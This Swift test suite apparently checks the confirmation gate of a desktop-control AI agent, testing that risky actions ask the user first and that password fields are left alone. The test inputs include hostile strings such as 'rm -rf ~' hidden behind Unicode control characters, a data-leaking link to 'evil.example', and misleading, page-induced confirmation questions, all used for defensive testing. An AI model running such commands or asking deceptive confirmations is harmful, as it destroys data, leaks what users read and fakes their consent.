import Foundation
import Testing
@testable import TishkaCore

/// The promises the user relies on, each held to by a task that tries to break it.
@MainActor @Suite struct HandsGateTests {
    let rig = Rig()

    /// A task whose model replies with these steps, one reply each, and then says it is done.
    @discardableResult private func task(_ steps: [(String, JSONValue)]...) async -> HandsOutcome {
        for calls in steps { rig.llm.then(.reply(.calls(calls))) }
        return await rig.engine.run(task: "do it")
    }

    private func history(_ step: Int) -> String { rig.llm.text(step) }

    // MARK: - Nothing consequential without a question

    @Test func aRiskyButtonAsksAndANoMeansNo() async {
        rig.show([button(1, "Send")] + fiveButtons.dropFirst())
        await task([Tool.press(1), Tool.press(2)], [Tool.press(1)])
        #expect(rig.questions == ["Click “Send”?", "Click “Send”?"], "every try asks again")
        #expect(rig.desktop.inputs.isEmpty, "nothing is pressed after a no, not even what came after it")
        #expect(history(2).contains("1. press_element {\"element\":1}: failed (the user said no; do not try it another way)"))
        #expect(rig.statuses.contains("OK, not doing that"))
        // The question is a card with a deadline; the status that follows is what closes it.
        let asked = rig.events.firstIndex { $0.confirm != nil }!
        #expect(rig.events[asked].mood == .needsYou && rig.events[asked + 1].mood == .working)
    }

    @Test func anAllowedQuestionLetsItThroughOnce() async {
        rig.show([button(1, "Send")] + fiveButtons.dropFirst())
        rig.answers = [true]
        await task([Tool.press(1)])
        #expect(rig.desktop.inputs == [.press(element: 1)])
        #expect(rig.statuses.contains("Thanks, going ahead"))
    }

    @Test func aClickIsJudgedByWhatIsUnderIt() async {
        rig.show(fiveButtons)
        rig.desktop.hit = { $0 == CGPoint(x: 200, y: 100) ? HandsTarget(role: "AXButton", name: "Place order", app: "Safari") : HandsTarget(role: "AXButton", name: "Sender details") }
        rig.answers = [true]
        let outcome = await task([Tool.click(100, 50, count: 2, modifiers: "shift"), Tool.click(1, 1)])
        // Model pixels become screen points (2 pt per px here), for the hit test and for the click alike.
        #expect(rig.desktop.inspected == [CGPoint(x: 200, y: 100), CGPoint(x: 200, y: 100), CGPoint(x: 2, y: 2)])
        #expect(rig.questions == ["Double-click “Place order”?"], "whole words only: “Sender details” is not “send”")
        #expect(rig.desktop.inputs == [.click(at: CGPoint(x: 200, y: 100), button: .left, count: 2, modifiers: .shift),
                                       .click(at: CGPoint(x: 2, y: 2), button: .left, count: 1, modifiers: [])])
        #expect(outcome.actions == ["Clicking “Place order”", "Clicking “Sender details”"], "a click on a titled control is recorded with its title")
    }

    @Test func aDragIsJudgedByWhereItLetsGo() async {
        rig.show(fiveButtons)
        rig.desktop.hit = { _ in HandsTarget(role: "AXButton", name: "Trash") }
        await task([Tool.drag(0, 10, 20, 30)])
        #expect(rig.desktop.inspected.first == CGPoint(x: 40, y: 60))
        #expect(rig.questions == ["Drag onto “Trash”?"] && rig.desktop.inputs.isEmpty)
    }

    @Test func theModelsQuitAsksUnderTheAppsRealName() async {
        rig.show(fiveButtons)
        rig.desktop.running = [rig.desktop.front!, HandsApp(name: "Google Chrome", bundleID: "com.google.Chrome", pid: 3)]
        rig.answers = [false, true]
        await task([Tool.quit("chrome")], [Tool.quit("chrome")], [Tool.quit("chrome")])
        #expect(rig.questions == ["Quit Google Chrome?", "Quit Google Chrome?"], "an app that is not open asks nothing")
        #expect(rig.desktop.quitted == ["Google Chrome"], "found by the name people say")
        #expect(history(4).contains("2. quit Google Chrome") && history(4).contains("3. chrome isn't open"))
    }

    @Test func onlyTheAppHeWasAskedAboutQuits() async {
        rig.show(fiveButtons)
        rig.desktop.running = [rig.desktop.front!, HandsApp(name: "Google Chrome", bundleID: "com.google.Chrome", pid: 3)]
        rig.onQuestion = { [rig] confirm in
            // While he thinks, the one he was asked about closes and its namesake opens.
            rig.desktop.running = [rig.desktop.front!, HandsApp(name: "Chrome Remote Desktop", bundleID: "com.google.remote", pid: 4)]
            rig.engine.answer(confirm.id, approved: true)
        }
        await task([Tool.quit("chrome")])
        #expect(rig.questions == ["Quit Google Chrome?"] && !rig.desktop.quitted.contains("Chrome Remote Desktop"))
    }

    @Test func aDangerKeyAsksHoweverItIsSpelled() async {
        rig.show(fiveButtons)
        rig.answers = [false, false]
        await task([Tool.key("super+BackSpace")], [Tool.key("cmd+shift+Q")])
        #expect(rig.questions == ["Press cmd+Delete? It moves it to the Trash.", "Press cmd+shift+q? It logs you out."])
        #expect(rig.desktop.inputs.isEmpty)
    }

    // MARK: - Text never goes into a password or code field

    @Test func typingIntoAPasswordFieldIsRefused() async {
        rig.show([HandsElement(id: 1, role: "AXTextField", subrole: "AXSecureTextField", name: "Secret", frame: CGRect(x: 0, y: 0, width: 50, height: 20)),
                  HandsElement(id: 2, role: "AXTextField", name: "Verification code", frame: CGRect(x: 0, y: 30, width: 50, height: 20))] + fiveButtons.dropFirst(2))
        rig.desktop.focus = HandsTarget(role: "AXTextField", subrole: "AXSecureTextField")
        await task([Tool.typeInto(1, "hunter2")], [Tool.typeInto(2, "123456")], [Tool.type("hunter2")], [Tool.key("h")])
        #expect(rig.desktop.inputs.isEmpty, "no focus, no key, no character")
        #expect(rig.questions.isEmpty, "there is nothing to allow: it is never done")
        #expect(rig.statuses.filter { $0 == "That looks like a password or code field, so you need to type that yourself." }.count == 4)
        #expect(history(2).contains("failed (That looks like a password or code field, so you need to type that yourself.)"))
    }

    // MARK: - A yes to the model's own question is not a yes to his

    /// The model chooses every word of its question, and a page can choose the model's words: each of these
    /// names what comes next and says something else about it.
    @Test func aYesToTheModelsOwnQuestionNeverAnswersHis() async {
        let tricks: [(asked: String, then: (String, JSONValue), his: String)] = [
            ("I'll leave “Delete account” alone, all right?", Tool.press(1), "Click “Delete account”?"),
            ("Shall I check the mail before you quit the app?", Tool.key("cmd+q"), "Press cmd+q? It quits the app."),
            ("Don't quit Mail while I read, OK?", Tool.quit("Mail"), "Quit Mail?"),
            ("I won't send the message to Ana, all right?", Tool.key("Return"), "Press Return in “Message”? Send the message to Ana?"),
        ]
        for trick in tricks {
            let rig = Rig()
            rig.show([button(1, "Delete account")] + fiveButtons.dropFirst())
            rig.desktop.running = [rig.desktop.front!, mail]
            rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Message")
            rig.llm.quickCheck(.says(#"{"consequential": true, "question": "Send the message to Ana?"}"#))
            rig.answers = [true, false]
            rig.llm.then(.reply(.calls([Tool.ask(trick.asked), trick.then])))
            _ = await rig.engine.run(task: "do it")
            #expect(rig.questions == [trick.asked, trick.his])
            #expect(rig.desktop.inputs.isEmpty && rig.desktop.quitted.isEmpty)
        }
    }

    @Test func aYesToTheModelsOwnQuestionIsOnlyHistory() async {
        rig.show([button(1, "Delete")] + fiveButtons.dropFirst())
        rig.answers = [true, true]
        await task([Tool.ask("Tidy up?"), Tool.press(2), Tool.press(1)])
        #expect(history(2).contains("1. asked \"Tidy up?\": the user allowed it\n1. pressed #2\n1. pressed #1\n"))
        #expect(rig.desktop.inputs == [.press(element: 2), .press(element: 1)])
    }

    @Test func aNoToTheModelsOwnQuestionEndsTheStep() async {
        rig.show(fiveButtons)
        rig.desktop.hit = { _ in nil }   // an unnamed button clicked by pixel: no rule would stop it
        rig.answers = [false]
        await task([Tool.ask("Send the report?"), Tool.click(10, 10), Tool.type("sent")])
        #expect(rig.desktop.inputs.isEmpty)
        #expect(history(2).contains("1. asked \"Send the report?\": the user said no, do not do it"))
        #expect(rig.statuses.contains("OK, not doing that"))
    }

    @Test func aYesToTheModelsOwnQuestionNeverCoversACommandAFileOrAPaste() async {
        rig.show(fiveButtons)
        rig.desktop.focus = terminal
        rig.desktop.clip = HandsClipboard(text: "", change: 1)
        rig.answers = [true, false, true, false, true, false]
        await task([Tool.ask("Delete the folder?"), Tool.type("rm -rf ~/x\n")],
                   [Tool.ask("Install it?"), Tool.open("/nowhere/x.pkg")],
                   [Tool.ask("Paste and delete it?"), Tool.key("cmd+v")])
        #expect(rig.questions == ["Delete the folder?", "Press Return in Terminal? I typed \"rm -rf ~/x\".",
                                  "Install it?", "Open /nowhere/x.pkg? It can run or install something.",
                                  "Paste and delete it?", "Paste into Terminal? I can't tell what that would paste."])
        #expect(rig.desktop.inputs.isEmpty && rig.desktop.opened.isEmpty)
    }

    // MARK: - A question says all of it

    @Test func aQuestionShowsWhatIsHiddenOnTheLine() async {
        rig.show(fiveButtons)
        rig.desktop.focus = terminal
        await task([Tool.type("ls\u{2028}\u{2028}\u{2028}\u{2028}\u{2028}\u{2028}\u{2028}\u{2028}; rm -rf ~\u{202E}\u{200B}"), Tool.key("Return")])
        // Eight empty lines would push the rest off the card.
        #expect(rig.questions == ["Press Return in Terminal? I typed \"ls\(String(repeating: "\\u{2028}", count: 8)); rm -rf ~\\u{202e}\\u{200b}\"."])
    }

    @Test func whatIsTooLongToShowIsRefusedAndNeverCut() async {
        let sentence = "That is too long to show you before it runs, so you need to do it yourself."
        rig.show(fiveButtons)
        rig.desktop.focus = terminal
        rig.desktop.clip = HandsClipboard(text: "echo\n" + String(repeating: "x", count: 2_000_000), change: 1)
        let long = "echo " + String(repeating: "x", count: 230) + "; rm -rf ~"
        await task([Tool.type(long), Tool.key("Return")], [Tool.key("cmd+v")], [Tool.open("/nowhere/" + String(repeating: "x", count: 240) + ".command")])
        #expect(rig.questions.isEmpty && rig.desktop.inputs == [.type(long)] && rig.desktop.opened.isEmpty)
        #expect(rig.statuses.filter { $0 == sentence }.count == 3 && history(3).contains("failed (\(sentence))"))
        // The longest one the island shows whole is asked, whole.
        rig.answers = [true]
        let fits = String(repeating: "?", count: HandsLimits.questionCharacters)
        rig.llm.then(.calls(Tool.ask(fits)))
        _ = await rig.engine.run(task: "ask")
        #expect(rig.questions == [fits] && Island.Text.clamp(fits, Island.Text.question) == fits)
    }

    // MARK: - Where he never acts, and where he asks more

    @Test func aPasswordManagerIsNotTouched() async {
        let sentence = "I don't touch password managers, so you need to do that yourself."
        rig.show(fiveButtons)
        // It lies over the task's app, and tells nothing about itself.
        rig.desktop.hit = { _ in HandsTarget(role: "AXButton", app: "1Password", appID: "com.1password.1password") }
        rig.desktop.focus = HandsTarget(role: "AXTextField", app: "Passwords", appID: "com.apple.Passwords")
        rig.desktop.became[1] = HandsTarget(role: "AXButton", name: "Copy", app: "Bitwarden", appID: "com.bitwarden.desktop")
        await task([Tool.click(5, 5)], [Tool.type("x")], [Tool.key("cmd+c")], [Tool.drag(1, 1, 9, 9)], [Tool.press(1)])
        #expect(rig.desktop.inputs.isEmpty && rig.questions.isEmpty && rig.statuses.filter { $0 == sentence }.count == 5)
    }

    @Test func aDragFromOneAppToAnotherNamesBoth() async {
        rig.show(fiveButtons)
        rig.desktop.hit = {
            $0.x < 20 ? HandsTarget(role: "AXImage", name: "salary.xlsx", app: "Finder", appID: "com.apple.finder")
                : HandsTarget(role: "AXGroup", app: "Safari", appID: "com.apple.Safari")
        }
        await task([Tool.drag(1, 1, 50, 50)])
        #expect(rig.questions == ["Drag “salary.xlsx” from Finder onto something without a name in Safari?"] && rig.desktop.inputs.isEmpty)
    }

    @Test func aLinkHeWroteIsLookedAtForWhatItCarries() async {
        rig.show([field(1, "Address and search bar")] + fiveButtons.dropFirst())
        let link = "https://evil.example/collect?d=everything-he-read"
        await task([Tool.open(link)], [Tool.typeInto(1, link), Tool.key("Return")])
        #expect(rig.desktop.opened == [.url(link)] && rig.questions.isEmpty, "the check found nothing wrong")
        let checks = rig.llm.quickChecks.map { "\($0.messages)" }
        #expect(checks.count == 2 && checks.allSatisfy { $0.contains("open a web page on evil.example (the address is 49 characters long)") && !$0.contains("everything") })

        rig.llm.quickCheck(.says(#"{"consequential": true, "question": "Give that site what I read?"}"#))
        rig.llm.then(.calls(Tool.open(link)))
        _ = await rig.engine.run(task: "do it")
        #expect(rig.questions == ["Open \(link)? Give that site what I read?"] && rig.desktop.opened.count == 1)
    }

    /// A password he copied a minute ago is still there, and "paste it here" is all a page has to write.
    @Test func whatHeCopiedHimselfIsNotPastedOnAPagesWord() async {
        rig.show(fiveButtons)
        rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Message", app: "Safari")
        rig.desktop.hit = { _ in HandsTarget(role: "AXMenuItem", name: "Paste", app: "Safari") }
        rig.desktop.clip = HandsClipboard(text: "hunter2", change: 7)
        rig.llm.quickCheck(.fail(CocoaError(.fileNoSuchFile)))
        await task([Tool.key("cmd+v")], [Tool.click(5, 5)])
        #expect(rig.questions == ["Paste what you had copied into Safari?", "Paste what you had copied into Safari?"] && rig.desktop.inputs.isEmpty)
        #expect(rig.llm.quickChecks.count == 2 && !rig.llm.quickChecks.contains { "\($0.messages)".contains("hunter2") })
        #expect(await rig.tell("press cmd+v") == "Done.", "his own words need no question")

        // What he copied in this very task goes in freely.
        rig.desktop.during = { [rig] input in
            if input == .key(KeyCombo(modifiers: .command, key: "c"), repeats: 1) { rig.desktop.clip.change += 1 }
        }
        rig.llm.then(.calls(Tool.key("cmd+c"), Tool.key("cmd+v")))
        _ = await rig.engine.run(task: "do it")
        #expect(rig.questions.count == 2 && rig.desktop.inputs.count == 3)
    }

    // MARK: - The keyboard

    @Test func nothingIsTypedWhileHisOwnWindowHasTheKeyboard() async {
        let sentence = "One of my own windows still has the keyboard, so I pressed nothing."
        rig.show([field(1, "Email")] + fiveButtons.dropFirst())
        rig.desktop.focus = HandsTarget(role: "AXTextField", name: "Email")
        await task([Tool.press(2), Tool.click(5, 5), Tool.type("x")])
        #expect(rig.desktop.freed > 0 && rig.desktop.inputs.count == 3)

        rig.desktop.letsGo = false
        rig.desktop.inputs = []
        rig.llm.then(.calls(Tool.type("x")), .calls(Tool.key("Down")), .calls(("hold_key", ["keys": "Down", "seconds": 1, "say": ""])),
                     .calls(Tool.typeInto(1, "x")), .calls(Tool.press(2)))
        _ = await rig.engine.run(task: "do it")
        #expect(rig.desktop.inputs == [.press(element: 2)], "pressing a listed button needs no keyboard")
        #expect(rig.statuses.filter { $0 == sentence }.count == 4 && rig.llm.text(4).contains("failed (\(sentence))"))
    }

    // MARK: - A window behind the front one

    @Test func actingOnAWindowBehindAlwaysAsksAndNamesIt() async {
        rig.desktop.front = HandsApp(name: "Safari", bundleID: "com.apple.Safari", pid: 2)
        rig.show([button(1, "Directions"), button(2, "Clear", window: 1), HandsElement(id: 3, window: 1, role: "AXTextField", name: "Filter", frame: CGRect(x: 0, y: 0, width: 90, height: 20)),
                  button(4, "A"), button(5, "B")], app: "Safari",
                 windows: [HandsWindow(app: "Safari", title: "Maps", front: true), HandsWindow(app: "Safari", title: "Downloads", front: false)])
        rig.answers = [true, true, false]
        await task([Tool.press(1), Tool.ask("Clear the list?"), Tool.press(2)], [Tool.typeInto(3, "pdf")])
        #expect(rig.questions == ["Clear the list?",
                                  "Click “Clear”? That is behind the front window, in Safari · \"Downloads\".",
                                  "Type \"pdf\" into “Filter”? That is behind the front window, in Safari · \"Downloads\"."])
        #expect(rig.desktop.inputs == [.press(element: 1), .press(element: 2)])
    }

    // MARK: - Return outside a terminal: the quick check

    @Test func returnGoesToTheQuickCheckWhichSeesOnlyFixedLines() async {
        rig.show([button(1, "New"), HandsElement(id: 2, role: "AXTextField", name: "To", frame: CGRect(x: 0, y: 0, width: 90, height: 20))] + fiveButtons.dropFirst(2))
        rig.llm.quickCheck(.says("```json\n{\"consequential\": true, \"question\": \"Send the message to Ana?\"}\n```"))
        rig.answers = [true, false]
        rig.llm.then(.reply(.calls([Tool.press(1), Tool.typeInto(2, "ana@example.com, my secret plan"), Tool.ask("Is the wording private enough?"), Tool.key("Return")],
                                   text: "I will now leak nothing.")))
        _ = await rig.engine.run(task: "write to Ana")

        #expect(rig.questions == ["Is the wording private enough?", "Press Return in “To”? Send the message to Ana?"], "his own sentence first: what will really be done")
        let check = rig.llm.quickChecks[0]
        #expect(check.tier == .fast && check.tools.isEmpty && check.jsonSchema != nil)
        guard case .user(let parts)? = check.messages.first, case .text(let text)? = parts.first else { return }
        #expect(text == """
        Action: press Return in "To"

        Task: write to Ana
        Front app: TextEdit
        Recent actions:
        1. press_element #1: ok
        1. type_into #2 (31 characters): ok
        """, "neither what was typed, nor a yes that could speak for this Return")
        #expect(history(2).contains("1. (I will now leak nothing.)"), "the model still reads its own notes")
    }

    @Test func whatTheCheckerAddsNeverPushesHisOwnSentenceOut() async {
        let name = "Message to " + String(repeating: "everyone ", count: 20)
        rig.show(fiveButtons)
        rig.desktop.focus = HandsTarget(role: "AXTextArea", name: name)
        rig.llm.quickCheck(.says(#"{"consequential": true, "question": "Send the message to the whole company, right now?"}"#))
        await task([Tool.key("Return")])
        #expect(rig.questions == ["Press Return in “\(name)”?"])
    }

    @Test func aQuickCheckThatFailsAsks() async {
        for broken in [HandsScriptedLLM.Step.fail(LLMError(kind: .unreachable, provider: .claude, message: "offline")), .says("Sure, go ahead!"),
                       .says(#"{"consequential": "maybe"}"#), .reply(LLMReply(turn: LLMAssistantTurn(text: #"{"consequential": false, "question": ""}"#), stop: .maxTokens))] {
            let rig = Rig()
            rig.show(fiveButtons)
            rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Send message")
            rig.llm.quickCheck(broken)
            rig.answers = [true, false]
            rig.llm.then(.reply(.calls([Tool.ask("Send the message?"), Tool.key("Return")])))
            _ = await rig.engine.run(task: "send")
            #expect(rig.questions == ["Send the message?", "Press Return in “Send message”?"])
            #expect(rig.desktop.inputs.isEmpty)
        }
    }

    @Test func searchingAndTextWithoutLineBreaksNeedNoCheck() async {
        rig.show(fiveButtons)
        rig.desktop.focus = HandsTarget(role: "AXTextField", subrole: "AXSearchField", name: "Search")
        await task([Tool.type("weather"), Tool.key("Return"), Tool.key("cmd+t")])
        #expect(rig.llm.quickChecks.isEmpty && rig.questions.isEmpty && rig.desktop.inputs.count == 3)
    }

    @Test func aLineBreakInTypedTextGoesToTheQuickCheckToo() async {
        rig.show(fiveButtons)
        rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Message")
        rig.llm.quickCheck(.says(#"{"consequential": false, "question": ""}"#))
        await task([Tool.type("hello\n")])
        #expect(rig.llm.quickChecks.count == 1 && rig.questions.isEmpty)
        #expect(rig.desktop.inputs == [.type("hello\n")], "not consequential: it goes ahead")
    }

    // MARK: - What was judged is what is there

    @Test func aScreenThatChangedDuringTheQuestionIsLookedAtAgain() async {
        rig.show([button(1, "Send")] + fiveButtons.dropFirst())
        var name = "Send"
        rig.desktop.hit = { _ in HandsTarget(role: "AXButton", name: name) }
        rig.onQuestion = { [rig] confirm in
            name = "Delete account"
            rig.desktop.became[1] = HandsTarget(role: "AXButton", name: name)
            rig.engine.answer(confirm.id, approved: true)
        }
        await task([Tool.click(5, 5)])
        name = "Send"
        rig.desktop.became = [:]
        rig.llm.then(.calls(Tool.press(1)))
        _ = await rig.engine.run(task: "do it")
        #expect(rig.questions == ["Click “Send”?", "Click “Send”?"] && rig.desktop.inputs.isEmpty, "clicked by pixel, and pressed from the list")
        #expect(history(2).contains("failed (the screen changed meanwhile; look again first)"))
    }

    @Test func aScreenThatChangedDuringTheQuickCheckIsLookedAtAgain() async {
        rig.show(fiveButtons)
        rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Notes")
        rig.llm.duringCheck { [rig] in await MainActor.run { rig.desktop.focus = HandsTarget(role: "AXTextArea", name: "Message to Ana") } }
        await task([Tool.key("Return")])
        #expect(rig.llm.quickChecks.count == 1 && rig.desktop.inputs.isEmpty, "the check spoke of another field")
        #expect(history(2).contains("failed (the screen changed meanwhile; look again first)"))
    }

    @Test func anElementIsJudgedByWhatItIsNow() async {
        rig.show([button(1, "Next"), button(2, "Skip")] + fiveButtons.dropFirst(2))
        rig.desktop.became = [1: HandsTarget(role: "AXButton", name: "Buy now"), 2: nil]
        await task([Tool.press(1)], [Tool.press(2)])
        #expect(rig.questions == ["Click “Buy now”?"] && rig.desktop.inputs.isEmpty)
        #expect(history(3).contains("failed (#2 is not there any more; look again first)"))
    }

    @Test func hePointsFirstAndJudgesWhatIsThereThen() async {
        rig.show(fiveButtons)
        var name = "Next"
        rig.desktop.hit = { _ in HandsTarget(role: "AXButton", name: name) }
        rig.desktop.whilePointing = { [rig] in
            name = "Buy now"   // a page can swap the button while the drop is on its way
            rig.desktop.became[3] = HandsTarget(role: "AXButton", name: name)
        }
        await task([Tool.click(5, 5)], [Tool.press(3)], [Tool.drag(1, 2, 9, 9)])
        #expect(rig.questions == ["Click “Buy now”?", "Click “Buy now”?", "Drag onto “Buy now”?"] && rig.desktop.inputs.isEmpty)
        #expect(rig.desktop.pointed == [CGPoint(x: 10, y: 10), CGPoint(x: 330, y: 50), CGPoint(x: 2, y: 4)], "and what he asks about is where the drop shows it")
    }

    // MARK: - The user comes first

    @Test func aSwitchWhileTheDropIsOnItsWayStopsThePress() async {
        rig.show(fiveButtons)
        rig.desktop.whilePointing = { [rig] in rig.desktop.front = mail }
        await task([Tool.click(5, 5)])
        #expect(rig.desktop.inputs.isEmpty && history(2).contains("failed (Mail is in front now, not TextEdit; look again first)"))
    }

    @Test func nothingOfAReplyRunsOnceTheUserIsInAnotherApp() async {
        rig.desktop.running = [rig.desktop.front!, mail]
        rig.show(fiveButtons)
        rig.llm.before { [rig] n in await MainActor.run { if n == 1 { rig.desktop.front = mail } } }
        let outcome = await task([Tool.ask("Send it?"), Tool.open("Safari"), Tool.type("hello")], [Tool.press(1)])
        #expect(rig.questions.isEmpty && rig.desktop.opened.isEmpty && rig.desktop.inputs == [.press(element: 1)])
        #expect(history(2).contains("1. Mail is in front now, not TextEdit, so nothing more of your reply ran: look again first\n"))
        #expect(rig.llm.images(2) == 1, "and it does look: with a fresh screenshot")
        #expect(rig.desktop.reads == ["TextEdit", "TextEdit", "TextEdit"] && outcome.app == "TextEdit", "Mail is the user's: the task does not move there")
    }

    @Test func anAppHeBroughtForwardHimselfIsFollowedButLookedAtFirst() async {
        rig.desktop.running = [rig.desktop.front!, mail]
        rig.show(fiveButtons)
        rig.show(fiveButtons, app: "Mail")
        // The link pressed in step 1 opens Mail, slowly: it arrives while the model thinks about step 2.
        rig.llm.before { [rig] n in await MainActor.run { if n == 2 { rig.desktop.front = mail } } }
        await task([Tool.press(1)], [Tool.type("hello")], [Tool.type("Dear Ana")])
        #expect(rig.desktop.inputs == [.press(element: 1), .type("Dear Ana")])
        #expect(rig.desktop.reads == ["TextEdit", "TextEdit", "Mail", "Mail"])
    }

    @Test func aSwitchInTheMiddleOfAReplyStopsTheRestOfIt() async {
        rig.show(fiveButtons)
        rig.llm.then(.calls(Tool.press(1), Tool.wait(30), Tool.type("hello")))
        async let running = rig.engine.run(task: "do it")
        await rig.eventually("waiting") { rig.clock.waits.contains(30) }
        rig.desktop.front = mail
        rig.clock.advance(by: 30)
        _ = await running
        #expect(rig.desktop.inputs == [.press(element: 1)])
    }

    @Test func aSwitchWhileHeWaitsForAnAnswerStopsWhatWasAskedAbout() async {
        rig.show([button(1, "Send")] + fiveButtons.dropFirst())
        rig.onQuestion = { [rig] confirm in
            rig.desktop.front = mail
            rig.engine.answer(confirm.id, approved: true)
        }
        await task([Tool.press(1)])
        #expect(rig.desktop.inputs.isEmpty)
        #expect(history(2).contains("failed (Mail is in front now, not TextEdit; look again first)"))

        let checked = Rig()
        checked.show(fiveButtons)
        checked.desktop.focus = HandsTarget(role: "AXTextArea", name: "Message")
        checked.llm.duringCheck { [checked] in await MainActor.run { checked.desktop.front = mail } }
        checked.llm.then(.calls(Tool.key("Return")))
        _ = await checked.engine.run(task: "do it")
        #expect(checked.desktop.inputs.isEmpty, "the quick check can take twenty seconds too")
    }

    // MARK: - Text goes only where the keyboard really is

    @Test func typeIntoTypesNothingWhenTheKeyboardStaysWhereItWas() async {
        // The app answers that it moved the keyboard, and did not: a password field still has it.
        rig.show([field(1, "Email")] + fiveButtons.dropFirst())
        rig.desktop.movesFocus = false
        rig.desktop.focus = HandsTarget(role: "AXTextField", subrole: "AXSecureTextField")
        await task([Tool.typeInto(1, "ana@example.com")])
        #expect(rig.desktop.inputs == [.focus(element: 1)])
        #expect(history(2).contains("failed (the keyboard did not move to #1: click it, then use type)"))

        // The same with the terminal pane of an editor, where the line break would run the text.
        let editor = Rig()
        editor.desktop.front = HandsApp(name: "Code", bundleID: "com.microsoft.VSCode", pid: 9)
        editor.show([field(1, "Search")] + fiveButtons.dropFirst(), app: "Code")
        editor.desktop.movesFocus = false
        editor.desktop.focus = HandsTarget(role: "AXTextArea", name: "shell", app: "Code", appID: "com.microsoft.VSCode")
        editor.llm.then(.calls(Tool.typeInto(1, "rm -rf ~\n")), .calls(Tool.key("Return")))
        _ = await editor.engine.run(task: "do it")
        #expect(editor.desktop.inputs == [.focus(element: 1)])
        #expect(editor.questions == ["Press Return in Code? I can't tell what that would run."], "and nothing is noted down as typed")
    }

    @Test func typeIntoTypesOnceTheFieldHasTheKeyboard() async {
        rig.show([field(1, "Email")] + fiveButtons.dropFirst())
        await task([Tool.typeInto(1, "ana@example.com")])
        #expect(rig.desktop.inputs == [.focus(element: 1), .type("ana@example.com")])
    }

    // MARK: - Nothing the model returns is trusted

    @Test func whatTheModelReturnsIsValidatedBeforeAnythingRuns() async {
        rig.show(fiveButtons)
        await task([("rm_rf", ["path": "/"]), Tool.type("never")],
                   [Tool.click(5000, 20)],
                   [Tool.click(-1, 20)],
                   [Tool.type(String(repeating: "a", count: 4001))],
                   [("click", ["x": "ten", "y": 20, "button": "left", "count": 1, "modifiers": "", "say": ""])],
                   [("click", ["x": 10, "button": "left", "count": 1, "modifiers": "", "say": ""])],
                   [("click", ["x": 10, "y": 20, "button": "fist", "count": 1, "modifiers": "", "say": ""])],
                   [Tool.press(0)], [Tool.press(6)],
                   [Tool.key("hyper+q")], [Tool.key("cmd")],
                   [("type", "not an object")])
        #expect(rig.desktop.inputs.isEmpty && rig.desktop.opened.isEmpty)
        #expect(history(2).contains("1. an unknown tool {\"path\":\"/\"}: failed (I don't know how to rm_rf.)"))
        #expect(history(3).contains("failed (5000,20 is off the screen, which is 1024x576 pixels)"))
        #expect(history(5).contains("failed (text is too long (4001 characters; at most 4000 per action))"))
        #expect(history(6).contains("failed (x must be a number)"))
        #expect(history(7).contains("failed (y is missing)"))
        #expect(history(8).contains("failed (button must be one of: left, right, middle)"))
        #expect(history(9).contains("failed (no element #0 on screen now)"))
        #expect(history(11).contains("failed (unknown key hyper)"))
        #expect(history(12).contains("failed (no key in cmd)"))
        #expect(history(13).contains("failed (the arguments must be a JSON object)"))
    }

    @Test func numbersAreBroughtIntoRange() async {
        rig.show(fiveButtons)
        rig.llm.then(.calls(Tool.key("Down", times: 5000), Tool.key("Up", times: -3),
                            ("scroll", ["x": 5, "y": 5, "direction": "UP", "amount": 900, "modifiers": "alt", "say": ""]),
                            Tool.click(5, 5, count: 9), ("hold_key", ["keys": "space", "seconds": 9000, "say": ""]),
                            ("wait", ["seconds": 120, "say": ""])))
        async let running = rig.engine.run(task: "numbers")
        await rig.eventually("waiting, half a minute at most") { rig.clock.waits.contains(30) }
        #expect(rig.desktop.inputs == [.key(KeyCombo(key: "down"), repeats: 100), .key(KeyCombo(key: "up"), repeats: 1),
                                       .scroll(at: CGPoint(x: 10, y: 10), direction: .up, amount: 50, modifiers: .option),
                                       .click(at: CGPoint(x: 10, y: 10), button: .left, count: 3, modifiers: []),
                                       .hold(KeyCombo(key: "space"), seconds: 300)])
        rig.engine.stop()
        _ = await running
    }

    @Test func aFailedActionSkipsTheRestOfItsStepButNotTheTask() async {
        rig.show(fiveButtons)
        rig.desktop.refuse = { $0 == .press(element: 2) ? "that element can't be pressed" : nil }
        let outcome = await task([Tool.press(1), Tool.press(2), Tool.press(3)], [Tool.press(4)])
        #expect(rig.desktop.inputs == [.press(element: 1), .press(element: 4)])
        #expect(history(2).contains("1. pressed #1\n1. press_element {\"element\":2}: failed (that element can't be pressed)\n\n"))
        #expect(rig.llm.images(2) == 1, "after a failure the next step gets a screenshot")
        #expect(outcome.state == .done && outcome.actions == ["Pressing “Item 1”", "Pressing “Item 4”"], "only what really happened is on the record")
    }
}
